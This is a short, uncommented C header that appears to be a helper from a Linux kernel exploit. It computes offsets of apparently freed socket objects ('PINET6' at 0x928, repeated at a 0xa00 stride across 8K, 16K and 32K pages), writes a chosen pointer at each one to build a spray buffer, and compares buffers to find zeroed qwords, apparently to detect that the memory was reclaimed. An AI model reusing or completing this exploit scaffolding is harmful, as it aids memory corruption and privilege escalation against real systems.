


#ifndef RECLAIM_MATH_H
#define RECLAIM_MATH_H

#include <stddef.h>
#include <stdint.h>
#include <string.h>

#define RM_OBJECTS  12U
#define RM_STRIDE   0xa00U
#define RM_PINET6   0x928U
#define RM_PKT_OFF  0x78U


#define RM_TEXT_8K   7800U
#define RM_TEXT_16K  16000U
#define RM_TEXT_32K  32400U


#define RM_PERIOD_8K   0x2000U
#define RM_PERIOD_16K  0x4000U
#define RM_PERIOD_32K  0x8000U


static void rm_build_template(unsigned char *buf, size_t len, uint64_t pointer)
{
	static const unsigned int texts[3] = {
		RM_TEXT_8K, RM_TEXT_16K, RM_TEXT_32K
	};
	static const uint64_t periods[3] = {
		RM_PERIOD_8K, RM_PERIOD_16K, RM_PERIOD_32K
	};
	unsigned int k, t;

	memset(buf, 0, len);
	for (k = 0; k < RM_OBJECTS; k++) {
		uint64_t raw = (uint64_t)k * RM_STRIDE + RM_PINET6;

		for (t = 0; t < 3; t++) {
			uint64_t at = raw % periods[t];

			if (at + RM_PKT_OFF + 8 <= texts[t] &&
			    at + RM_PKT_OFF + 8 <= len)
				memcpy(buf + at + RM_PKT_OFF, &pointer, 8);
		}
	}
}

struct rm_diff {
	unsigned int zeroed;
	unsigned int other;
	unsigned int first_off;
	uint64_t first_expected;
	uint64_t first_got;
};


static void rm_diff_buffer(const unsigned char *expected,
			   const unsigned char *got, size_t len,
			   struct rm_diff *out)
{
	unsigned long off;

	memset(out, 0, sizeof(*out));
	for (off = 0; off + 8 <= len; off += 8) {
		uint64_t exp, val;

		memcpy(&exp, expected + off, 8);
		memcpy(&val, got + off, 8);
		if (exp == val)
			continue;
		if (exp != 0 && val == 0) {
			out->zeroed++;
		} else {
			out->other++;
		}
		if (out->first_off == 0 && out->zeroed + out->other == 1) {
			out->first_off = (unsigned int)off;
			out->first_expected = exp;
			out->first_got = val;
		}
	}
}

#endif
